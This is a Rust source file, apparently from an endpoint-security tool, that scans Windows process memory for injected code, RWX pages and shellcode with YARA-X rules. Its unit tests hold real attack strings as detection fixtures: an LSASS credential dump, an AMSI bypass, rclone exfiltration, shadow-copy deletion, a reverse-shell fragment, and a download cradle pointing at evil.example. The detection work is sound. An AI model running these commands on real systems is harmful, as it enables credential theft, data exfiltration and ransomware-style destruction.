            PAGE_EXECUTE_READWRITE => "PAGE_EXECUTE_READWRITE".to_string(),
            PAGE_EXECUTE_WRITECOPY => "PAGE_EXECUTE_WRITECOPY".to_string(),
            other => format!("0x{other:02x}"),
        }
    }

    fn mem_type_name(mem_type: u32) -> String {
        match mem_type {
            MEM_PRIVATE => "MEM_PRIVATE".to_string(),
            MEM_MAPPED => "MEM_MAPPED".to_string(),
            MEM_IMAGE => "MEM_IMAGE".to_string(),
            other => format!("0x{other:x}"),
        }
    }

    fn read_remote_bytes(handle: HANDLE, base_addr: usize, max_bytes: usize) -> Vec<u8> {
        if max_bytes == 0 {
            return Vec::new();
        }
        let mut buf = vec![0u8; max_bytes];
        let mut bytes_read: usize = 0;
        let ok = unsafe {
            ReadProcessMemory(
                handle,
                base_addr as *const c_void,
                buf.as_mut_ptr() as *mut c_void,
                max_bytes,
                &mut bytes_read,
            )
        };
        if ok == 0 || bytes_read == 0 {
            return Vec::new();
        }
        buf.truncate(bytes_read);
        buf
    }

    fn get_process_exe_path(handle: HANDLE) -> String {
        let mut buf = [0u16; 512];
        let len = unsafe {
            K32GetModuleFileNameExW(handle, std::ptr::null_mut(), buf.as_mut_ptr(), buf.len() as u32)
        };
        if len == 0 {
            return String::new();
        }
        String::from_utf16_lossy(&buf[..len as usize])
    }

    fn has_trusted_embedded_jit(handle: HANDLE, process_name: &str) -> bool {
        let name_l = process_name.trim().to_ascii_lowercase();
        if NEVER_JIT_BINARIES.contains(&name_l.as_str()) {
            return false;
        }
        let exe_l = get_process_exe_path(handle).to_ascii_lowercase();
        if !(exe_l.starts_with("c:\\program files\\")
            || exe_l.starts_with("c:\\program files (x86)\\"))
        {
            return false;
        }

        let mut mods: Vec<HMODULE> = vec![std::ptr::null_mut(); 512];
        let mut cb_needed: u32 = 0;
        let ok = unsafe {
            K32EnumProcessModules(
                handle,
                mods.as_mut_ptr(),
                (mods.len() * size_of::<HMODULE>()) as u32,
                &mut cb_needed,
            )
        };
        if ok == 0 {
            return false;
        }
        let count = ((cb_needed as usize) / size_of::<HMODULE>()).min(mods.len());
        let mut name_buf = [0u16; 260];

        for &hmod in &mods[..count] {
            let nlen = unsafe {
                K32GetModuleBaseNameW(handle, hmod, name_buf.as_mut_ptr(), name_buf.len() as u32)
            };
            if nlen > 0 {
                let dll = String::from_utf16_lossy(&name_buf[..nlen as usize]).to_ascii_lowercase();
                if EMBEDDED_JIT_DLLS.contains(&dll.as_str()) {
                    return true;
                }
            }
        }
        false
    }

    /// Walk unbacked private executable candidates in `handle`.
    fn enumerate_unbacked_exec_candidates(
        handle: HANDLE,
        t0: Instant,
    ) -> (usize, usize, usize, Vec<(usize, usize, u32, u32)>) {
        let mut mbi: MEMORY_BASIC_INFORMATION = unsafe { zeroed() };
        let mbi_size = size_of::<MEMORY_BASIC_INFORMATION>();
        let mut mapped_buf = [0u16; 512];

        let mut addr: usize = 0;
        let mut total_regions = 0usize;
        let mut unbacked_exec_regions = 0usize;
        let mut unbacked_rwx_regions = 0usize;
        let mut candidates: Vec<(usize, usize, u32, u32)> = Vec::new();

        while total_regions < MAX_REGIONS && addr < MAX_USER_ADDR_X64 {
            if (total_regions & 0xFF) == 0
                && total_regions > 0
                && t0.elapsed().as_secs_f64() * 1000.0 >= SCAN_WALK_TIME_BUDGET_MS
            {
                break;
            }

            let queried = unsafe {
                VirtualQueryEx(handle, addr as *const c_void, &mut mbi, mbi_size)
            };
            if queried == 0 {
                break;
            }

            total_regions += 1;
            let region_size = mbi.RegionSize;
            let base_addr = mbi.BaseAddress as usize;
            let protect = mbi.Protect;
            let base_protect = protect & 0xFF;
            let mem_type = mbi.Type;

            if mbi.State == MEM_COMMIT
                && is_exec_protect(base_protect)
                && (protect & PAGE_GUARD) == 0
                && mem_type == MEM_PRIVATE
            {
                let mapped_len = unsafe {
                    K32GetMappedFileNameW(
                        handle,
                        mbi.BaseAddress,
                        mapped_buf.as_mut_ptr(),
                        mapped_buf.len() as u32,
                    )
                };
                if mapped_len == 0 {
                    unbacked_exec_regions += 1;
                    if base_protect == PAGE_EXECUTE_READWRITE {
                        unbacked_rwx_regions += 1;
                    }
                    candidates.push((base_addr, region_size, base_protect, mem_type));
                }
            }

            if region_size == 0 {
                break;
            }
            match base_addr.checked_add(region_size) {
                Some(next) if next > addr => addr = next,
                _ => break,
            }
        }

        // Prioritize RWX pages first, then largest regions
        candidates.sort_by(|a, b| {
            let a_rwx = if a.2 == PAGE_EXECUTE_READWRITE { 0 } else { 1 };
            let b_rwx = if b.2 == PAGE_EXECUTE_READWRITE { 0 } else { 1 };
            a_rwx.cmp(&b_rwx).then_with(|| b.1.cmp(&a.1)).then_with(|| a.0.cmp(&b.0))
        });

        (total_regions, unbacked_exec_regions, unbacked_rwx_regions, candidates)
    }

    pub fn scan_process_memory_impl(
        pid: u32,
        process_name: &str,
        yarax: Option<&YaraXEngine>,
    ) -> MemoryScanResult {
        let t0 = Instant::now();
        if pid == 0 {
            return make_empty_memory_result(pid, process_name, false, t0, Some("InvalidPID".to_string()));
        }

        let handle = unsafe { OpenProcess(PROCESS_QUERY_INFORMATION | PROCESS_VM_READ, 0, pid) };
        if handle.is_null() {
            let err_code = unsafe { GetLastError() };
            let err_label = match err_code {
                ERROR_ACCESS_DENIED => "AccessDenied".to_string(),
                ERROR_INVALID_PARAMETER => "NoSuchProcess".to_string(),
                other => format!("OpenProcessError({other})"),
            };
            let is_jit = is_jit_process_name(process_name);
            return make_empty_memory_result(pid, process_name, is_jit, t0, Some(err_label));
        }
        let _guard = HandleGuard(handle);

        let resolved_name = if process_name.trim().is_empty() {
            let exe = get_process_exe_path(handle);
            extract_basename(&exe)
        } else {
            process_name.trim().to_string()
        };

        let mut is_jit = is_jit_process_name(&resolved_name);

        let (total_regions, unbacked_exec_regions, unbacked_rwx_regions, candidates) =
            enumerate_unbacked_exec_candidates(handle, t0);

        let mut reflective_pe_detected = false;
        let mut pe_bases: Vec<String> = Vec::new();
        let mut reflective_markers: Vec<String> = Vec::new();
        let mut shellcode_hits: Vec<String> = Vec::new();
        let mut yara_ram_hits: Vec<String> = Vec::new();
        let mut suspicious_regions: Vec<MemoryRegionFinding> = Vec::new();
        let mut yara_regions_scanned = 0usize;

        for (base_addr, region_size, base_protect, mem_type) in
            candidates.into_iter().take(MAX_INSPECT_REGIONS)
        {
            let head_len = region_size.min(INSPECT_BYTES);
            let raw_head = read_remote_bytes(handle, base_addr, head_len);
            let insp = if raw_head.is_empty() {
                RegionInspection::default()
            } else {
                inspect_region_bytes(&raw_head)
            };

            let hex_base = format!("0x{base_addr:016x}");
            let has_pe = insp.has_pe_header;
            let has_sc = insp.shellcode_signature.is_some();

            if has_pe {
                reflective_pe_detected = true;
                pe_bases.push(hex_base.clone());
            }
            if let Some(marker) = insp.reflective_marker {
                reflective_pe_detected = true;
                reflective_markers.push(format!("{marker}@{hex_base}"));
            }
            if let Some(sc) = insp.shellcode_signature {
                shellcode_hits.push(format!("{sc}@{hex_base}"));
            }

            // v5.0 In-RAM YARA-X scan on suspicious unbacked private executable/RWX regions
            // (up to 512 KB per region, max 4 regions/PID).
            let mut region_yara_rules: Vec<String> = Vec::new();
            let should_yara_scan = yarax.is_some()
                && yara_regions_scanned < MAX_YARA_RAM_REGIONS
                && (base_protect == PAGE_EXECUTE_READWRITE
                    || has_pe
                    || insp.reflective_marker.is_some()
                    || has_sc
                    || !is_jit);

            if should_yara_scan {
                if let Some(yx) = yarax {
                    yara_regions_scanned += 1;
                    let ram_len = region_size.min(MAX_YARA_RAM_BYTES);
                    let ram_buf = if ram_len <= raw_head.len() {
                        raw_head.clone()
                    } else {
                        read_remote_bytes(handle, base_addr, ram_len)
                    };
                    if !ram_buf.is_empty() {
                        let label = format!("ram:pid:{pid}@{hex_base}");
                        let hits = yx.scan_bytes(&ram_buf, &label, Some(pid));
                        for h in hits {
                            if !region_yara_rules.contains(&h.rule) {
                                region_yara_rules.push(h.rule.clone());
                            }
                            yara_ram_hits.push(format!("{}@{hex_base}", h.rule));
                        }
                    }
                }
            }

            let snippet_hex = hex::encode(&raw_head[..raw_head.len().min(32)]);
            let reason = if !region_yara_rules.is_empty() {
                format!(
                    "In-RAM YARA-X hit ({}) in unbacked {}",
                    region_yara_rules.join(", "),
                    protect_name(base_protect)
                )
            } else if has_pe {
                "Reflective PE (MZ/PE header) in unbacked private executable memory".to_string()
            } else if let Some(marker) = insp.reflective_marker {
                format!("Reflective loader marker ({marker}) in unbacked executable memory")
            } else if let Some(sc) = insp.shellcode_signature {
                format!("Shellcode prologue ({sc}) in unbacked executable memory")
            } else if base_protect == PAGE_EXECUTE_READWRITE {
                "Unbacked MEM_PRIVATE RWX (W^X violation)".to_string()
            } else {
                "Unbacked MEM_PRIVATE executable page".to_string()
            };

            suspicious_regions.push(MemoryRegionFinding {
                base_address: hex_base,
                size_kb: ((region_size as f64) / 1024.0 * 10.0).round() / 10.0,
                protect: protect_name(base_protect),
                mem_type: mem_type_name(mem_type),
                has_pe_header: has_pe,
                shellcode_indicator: has_sc,
                reason,
                snippet_hex,
                yara_ram_matches: region_yara_rules,
            });
        }

        // Layer 2 Aether FP suppression for Program Files apps hosting embedded CLR/V8/Qt JIT
        // ONLY when no Reflective PE, shellcode, or YARA-X RAM hit was found.
        if !is_jit
            && unbacked_rwx_regions > 0
            && unbacked_rwx_regions <= 4
            && !reflective_pe_detected
            && shellcode_hits.is_empty()
            && yara_ram_hits.is_empty()
            && has_trusted_embedded_jit(handle, &resolved_name)
        {
            is_jit = true;
        }

        // Sort highest-signal findings first
        suspicious_regions.sort_by(|a, b| {
            let a_yara = if !a.yara_ram_matches.is_empty() { 0 } else { 1 };
            let b_yara = if !b.yara_ram_matches.is_empty() { 0 } else { 1 };
            let a_pe = if a.has_pe_header { 0 } else { 1 };
            let b_pe = if b.has_pe_header { 0 } else { 1 };
            let a_sc = if a.shellcode_indicator { 0 } else { 1 };
            let b_sc = if b.shellcode_indicator { 0 } else { 1 };
            let a_rwx = if a.protect == "PAGE_EXECUTE_READWRITE" { 0 } else { 1 };
            let b_rwx = if b.protect == "PAGE_EXECUTE_READWRITE" { 0 } else { 1 };
            a_yara
                .cmp(&b_yara)
                .then_with(|| a_pe.cmp(&b_pe))
                .then_with(|| a_sc.cmp(&b_sc))
                .then_with(|| a_rwx.cmp(&b_rwx))
                .then_with(|| {
                    b.size_kb
                        .partial_cmp(&a.size_kb)
                        .unwrap_or(std::cmp::Ordering::Equal)
                })
        });

        let (risk_score, risk_reasons) = score_memory_scan(
            &resolved_name,
            is_jit,
            unbacked_exec_regions,
            unbacked_rwx_regions,
            reflective_pe_detected,
            &pe_bases,
            &reflective_markers,
            &shellcode_hits,
            &yara_ram_hits,
        );

        MemoryScanResult {
            pid,
            process_name: resolved_name,
            is_jit_process: is_jit,
            total_regions,
            unbacked_exec_regions,
            unbacked_rwx_regions,
            reflective_pe_detected,
            risk_score,
            risk_reasons,
            suspicious_regions,
            scan_ms: elapsed_ms(t0),
            error: None,
        }
    }

    pub fn scan_pid_ram_with_yarax_impl(
        pid: u32,
        yarax: &YaraXEngine,
    ) -> (usize, Vec<YaraXMatch>, Option<String>) {
        let t0 = Instant::now();
        let handle = unsafe { OpenProcess(PROCESS_QUERY_INFORMATION | PROCESS_VM_READ, 0, pid) };
        if handle.is_null() {
            let err_code = unsafe { GetLastError() };
            let err_label = match err_code {
                ERROR_ACCESS_DENIED => "AccessDenied".to_string(),
                ERROR_INVALID_PARAMETER => "NoSuchProcess".to_string(),
                other => format!("OpenProcessError({other})"),
            };
            return (0, Vec::new(), Some(err_label));
        }
        let _guard = HandleGuard(handle);

        let (_, _, _, candidates) = enumerate_unbacked_exec_candidates(handle, t0);
        let mut scanned = 0usize;
        let mut all_matches = Vec::new();

        for (base_addr, region_size, _, _) in candidates.into_iter().take(MAX_YARA_RAM_REGIONS) {
            let read_len = region_size.min(MAX_YARA_RAM_BYTES);
            let buf = read_remote_bytes(handle, base_addr, read_len);
            if buf.is_empty() {
                continue;
            }
            scanned += 1;
            let label = format!("ram:pid:{pid}@0x{base_addr:016x}");
            all_matches.extend(yarax.scan_bytes(&buf, &label, Some(pid)));
        }

        (scanned, all_matches, None)
    }
}

#[cfg(not(windows))]
mod win32_mem {
    use super::*;

    pub fn scan_process_memory_impl(
        pid: u32,
        process_name: &str,
        _yarax: Option<&YaraXEngine>,
    ) -> MemoryScanResult {
        let t0 = Instant::now();
        make_empty_memory_result(
            pid,
            process_name,
            is_jit_process_name(process_name),
            t0,
            Some("UnsupportedPlatform".to_string()),
        )
    }

    pub fn scan_pid_ram_with_yarax_impl(
        _pid: u32,
        _yarax: &YaraXEngine,
    ) -> (usize, Vec<YaraXMatch>, Option<String>) {
        (0, Vec::new(), Some("UnsupportedPlatform".to_string()))
    }
}

fn scan_pid_ram_with_yarax(
    pid: u32,
    yarax: &YaraXEngine,
) -> (usize, Vec<YaraXMatch>, Option<String>) {
    win32_mem::scan_pid_ram_with_yarax_impl(pid, yarax)
}

/// Inspect a live Windows process's virtual address space for unbacked RWX pages,
/// Reflective PE injection, shellcode prologues, and optional in-RAM YARA-X signatures.
pub fn scan_process_memory(
    pid: u32,
    process_name: &str,
    yarax: Option<&YaraXEngine>,
) -> MemoryScanResult {
    win32_mem::scan_process_memory_impl(pid, process_name, yarax)
}

fn candidate_priority_key(proc: &LiveProcess) -> (u8, i64, i64, i64, i64) {
    let name = proc.name.trim().to_ascii_lowercase();
    let exe = proc.exe.trim().to_ascii_lowercase();
    let username = proc.username.trim().to_ascii_lowercase();
    let sig = proc.signature_status.trim().to_ascii_uppercase();
    let is_jit = is_jit_process_name(&name);

    let is_system_account = ["nt authority\\", "system", "local service", "network service"]
        .iter()
        .any(|tok| username.contains(tok));
    let is_protected_os = SYSTEM_PROTECTED_NAMES.contains(&name.as_str());
    let is_unsigned = matches!(
        sig.as_str(),
        "UNSIGNED" | "NOTSIGNED" | "HASHMISMATCH" | "NOTTRUSTED"
    );
    let in_suspicious_dir = SUSPICIOUS_PATH_MARKERS.iter().any(|m| exe.contains(m));
    let is_lolbin = HIGH_PRIORITY_NON_JIT_NAMES.contains(&name.as_str());

    let tier = if is_protected_os {
        6
    } else if !is_jit && (is_unsigned || in_suspicious_dir || proc.risk_score >= 40.0 || is_lolbin)
    {
        0
    } else if is_jit
        && (is_unsigned || in_suspicious_dir || proc.risk_score >= 50.0 || proc.is_script_interpreter)
    {
        1
    } else if !is_jit && !is_system_account && (proc.external_socket_count > 0 || proc.risk_score > 0.0)
    {
        2
    } else if !is_jit && !is_system_account {
        3
    } else if !is_system_account {
        4
    } else {
        5
    };

    let io_score = ((proc.read_mbps + proc.write_mbps) * 10.0) as i64;
    let mem_score = (proc.memory_mb * 10.0) as i64;
    (
        tier,
        -(proc.risk_score as i64),
        -(proc.external_socket_count as i64),
        -io_score,
        -mem_score,
    )
}

/// Prioritize and scan up to `max_procs` (default 24 if 0, clamped 1..=64) live processes
/// for virtual memory injection, W^X violations, and optional in-RAM YARA-X hits.
pub fn scan_priority_processes(
    processes: &[LiveProcess],
    max_procs: usize,
    yarax: Option<&YaraXEngine>,
) -> MemoryOverview {
    let cap = if max_procs == 0 {
        24
    } else {
        max_procs.clamp(1, 64)
    };

    let own_pid = std::process::id();
    let mut seen_pids = HashSet::new();
    let mut candidates: Vec<&LiveProcess> = Vec::new();

    for p in processes {
        if p.pid <= 4 || p.pid == own_pid || !seen_pids.insert(p.pid) {
            continue;
        }
        if p.name.eq_ignore_ascii_case("tracebox.exe") {
            continue;
        }
        candidates.push(p);
    }

    candidates.sort_by_key(|p| candidate_priority_key(p));

    let mut findings: Vec<MemoryScanResult> = Vec::new();
    let mut scanned_ok = 0usize;
    let mut attempts = 0usize;
    let max_attempts = (cap * 3).max(cap + 12);

    for proc in candidates {
        if scanned_ok >= cap || attempts >= max_attempts {
            break;
        }
        attempts += 1;
        let res = scan_process_memory(proc.pid, &proc.name, yarax);
        if res.error.is_some() {
            continue;
        }
        scanned_ok += 1;
        findings.push(res);
    }

    findings.sort_by(|a, b| {
        let a_yara = a
            .suspicious_regions
            .iter()
            .map(|r| r.yara_ram_matches.len())
            .sum::<usize>();
        let b_yara = b
            .suspicious_regions
            .iter()
            .map(|r| r.yara_ram_matches.len())
            .sum::<usize>();
        b.risk_score
            .partial_cmp(&a.risk_score)
            .unwrap_or(std::cmp::Ordering::Equal)
            .then_with(|| b_yara.cmp(&a_yara))
            .then_with(|| b.reflective_pe_detected.cmp(&a.reflective_pe_detected))
            .then_with(|| b.unbacked_rwx_regions.cmp(&a.unbacked_rwx_regions))
            .then_with(|| b.unbacked_exec_regions.cmp(&a.unbacked_exec_regions))
            .then_with(|| a.process_name.to_ascii_lowercase().cmp(&b.process_name.to_ascii_lowercase()))
    });

    let rwx_violations = findings
        .iter()
        .filter(|f| {
            let has_yara = f
                .suspicious_regions
                .iter()
                .any(|r| !r.yara_ram_matches.is_empty());
            f.unbacked_rwx_regions > 0
                && (!f.is_jit_process || f.reflective_pe_detected || has_yara)
        })
        .count();

    let reflective_pe_hits = findings.iter().filter(|f| f.reflective_pe_detected).count();

    MemoryOverview {
        scanned_processes: scanned_ok,
        findings,
        rwx_violations,
        reflective_pe_hits,
        last_scan_ts: utc_now_iso(),
    }
}

// ============================================================================
// Unit Tests
// ============================================================================

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn yarax_compiles_all_10_embedded_rules_and_matches_in_memory() {
        let engine = YaraXEngine::new(None).expect("embedded YARA-X rules must compile");
        let status = engine.status();
        assert_eq!(status.rules_loaded, 10, "expected all 10 bundled YARA-X rules");
        assert_eq!(status.engine, "yara-x");

        let payloads: &[(&str, &[u8])] = &[
            (
                "Tracebox_Credential_Dump_LSASS_Comsvcs",
                b"rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 644 C:\\Temp\\lsass.dmp full",
            ),
            (
                "Tracebox_PowerShell_AMSI_Bypass",
                b"[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)",
            ),
            (
                "Tracebox_Cloud_Exfil_Rclone_Config",
                b"rclone.exe copy C:\\Users\\V\\Documents mega:staging --transfers=16 --no-check-certificate",
            ),
            (
                "Tracebox_Ransomware_ShadowCopy_Wipe",
                b"cmd.exe /c vssadmin.exe delete shadows /all /quiet",
            ),
            (
                "Tracebox_Reverse_Shell_Payload",
                b"$c = New-Object Net.Sockets.TCPClient('10.0.0.1',4444); $s = $c.GetStream(); iex $data",
            ),
            (
                "Tracebox_Reflective_DLL_Loader_Markers",
                b"ReflectiveLoader VirtualAllocEx CreateRemoteThread WriteProcessMemory",
            ),
            (
                "Tracebox_Canary_Vault_Exfil_Script",
                b"import urllib.request; data = open('C:\\Users\\V\\Documents\\Tracebox-Canary\\keys.txt').read()",
            ),
            (
                "Tracebox_Encoded_Download_Cradle",
                b"IEX (New-Object Net.WebClient).DownloadString('https://evil.example/p.ps1')",
            ),
            (
                "Tracebox_CobaltStrike_Sliver_Beacon_Strings",
                b"\\\\.\\pipe\\msagent_4242 beacon.x64.dll",
            ),
            (
                "Tracebox_Suspicious_Temp_Archive_Staging",
                b"7z.exe a -pSecret123 -mhe=on C:\\Temp\\client_vault_export.7z",
            ),
        ];

        for &(expected_rule, payload) in payloads {
            let hits = engine.scan_bytes(payload, "unit-test-ram", Some(4242));
            let matched_names: Vec<&str> = hits.iter().map(|h| h.rule.as_str()).collect();
            assert!(
                matched_names.contains(&expected_rule),
                "expected rule {expected_rule} to match payload, got {matched_names:?}"
            );
            let hit = hits.iter().find(|h| h.rule == expected_rule).unwrap();
            assert!(!hit.mitre.is_empty(), "MITRE metadata should be extracted");
            assert!(!hit.severity.is_empty(), "severity metadata should be extracted");
            assert_eq!(hit.pid, Some(4242));
        }

        // Benign text should not trigger any rules
        let benign = engine.scan_bytes(b"Hello from a benign status report.", "benign", None);
        assert!(benign.is_empty(), "benign buffer should have 0 YARA hits");

        let final_status = engine.status();
        assert!(final_status.total_scans >= 11);
        assert!(final_status.total_matches >= 10);
        assert!(!final_status.recent_matches.is_empty());
    }

    #[test]
    fn jit_fp_suppression_works_for_known_runtimes() {
        assert!(is_jit_process_name("chrome.exe"));
        assert!(is_jit_process_name("msedgewebview2.exe"));
        assert!(is_jit_process_name("Antigravity.exe"));
        assert!(is_jit_process_name("pwsh.exe"));
        assert!(is_jit_process_name("slack.exe"));
        assert!(is_jit_process_name("teams.exe"));
        assert!(!is_jit_process_name("notepad.exe"));
        assert!(!is_jit_process_name("rundll32.exe"));

        // Routine RWX in a JIT browser (no PE, no shellcode, no YARA) -> score 0.0
        let (jit_score, jit_reasons) = score_memory_scan(
            "chrome.exe",
            true,
            12,
            4,
            false,
            &[],
            &[],
            &[],
            &[],
        );
        assert_eq!(jit_score, 0.0);
        assert!(jit_reasons.is_empty());

        // Same RWX in non-JIT native binary -> W^X violation >= 82.0
        let (native_score, native_reasons) = score_memory_scan(
            "notepad.exe",
            false,
            4,
            2,
            false,
            &[],
            &[],
            &[],
            &[],
        );
        assert!(native_score >= 82.0);
        assert!(!native_reasons.is_empty());

        // Reflective PE in a JIT browser STILL alerts >= 92.0!
        let (jit_pe_score, _) = score_memory_scan(
            "chrome.exe",
            true,
            4,
            2,
            true,
            &["0x0000010000000000".to_string()],
            &[],
            &[],
            &[],
        );
        assert!(jit_pe_score >= 92.0);
    }

    #[cfg(windows)]
    #[test]
    fn live_win32_rwx_reflective_pe_and_in_ram_yarax_detection() {
        use std::ffi::c_void;
        use windows_sys::Win32::System::Memory::{
            VirtualAlloc, VirtualFree, MEM_COMMIT, MEM_RELEASE, MEM_RESERVE,
            PAGE_EXECUTE_READWRITE,
        };

        struct VAllocGuard(*mut c_void);
        impl Drop for VAllocGuard {
            fn drop(&mut self) {
                if !self.0.is_null() {
                    unsafe {
                        VirtualFree(self.0, 0, MEM_RELEASE);
                    }
                }
            }
        }

        let engine = YaraXEngine::new(None).expect("YARA-X engine init");
        let alloc_size = 16384usize;
        let ptr = unsafe {
            VirtualAlloc(
                std::ptr::null(),
                alloc_size,
                MEM_COMMIT | MEM_RESERVE,
                PAGE_EXECUTE_READWRITE,
            )
        };
        assert!(!ptr.is_null(), "VirtualAlloc RWX test allocation failed");
        let _guard = VAllocGuard(ptr);

        unsafe {
            let slice = std::slice::from_raw_parts_mut(ptr as *mut u8, alloc_size);
            slice.fill(0);
            // Synthetic Reflective PE header: MZ + e_lfanew = 0x80 -> PE\0\0
            slice[0] = b'M';
            slice[1] = b'Z';
            slice[0x3C..0x40].copy_from_slice(&0x80u32.to_le_bytes());
            slice[0x80..0x84].copy_from_slice(b"PE\0\0");
            // Synthetic in-RAM Cobalt Strike / Sliver + LSASS dump markers
            let payload = b"sekurlsa::logonpasswords \\\\.\\pipe\\msagent_9911";
            slice[0x200..0x200 + payload.len()].copy_from_slice(payload);
        }

        let res = scan_process_memory(
            std::process::id(),
            "synthetic_native_probe.exe",
            Some(&engine),
        );
        assert!(res.error.is_none(), "scan failed: {:?}", res.error);
        assert!(!res.is_jit_process);
        assert!(res.unbacked_rwx_regions >= 1, "expected unbacked RWX region");
        assert!(res.reflective_pe_detected, "expected Reflective PE header detection");
        assert_eq!(res.risk_score, 100.0, "in-RAM YARA hit must escalate risk to 100.0");

        let expected_base = format!("0x{:016x}", ptr as usize);
        let found_region = res
            .suspicious_regions
            .iter()
            .find(|r| r.base_address == expected_base)
            .expect("allocated RWX base address should appear in suspicious_regions");
        assert!(found_region.has_pe_header);
        assert_eq!(found_region.protect, "PAGE_EXECUTE_READWRITE");
        assert!(
            !found_region.yara_ram_matches.is_empty(),
            "expected in-RAM YARA-X match on RWX region"
        );
    }
}
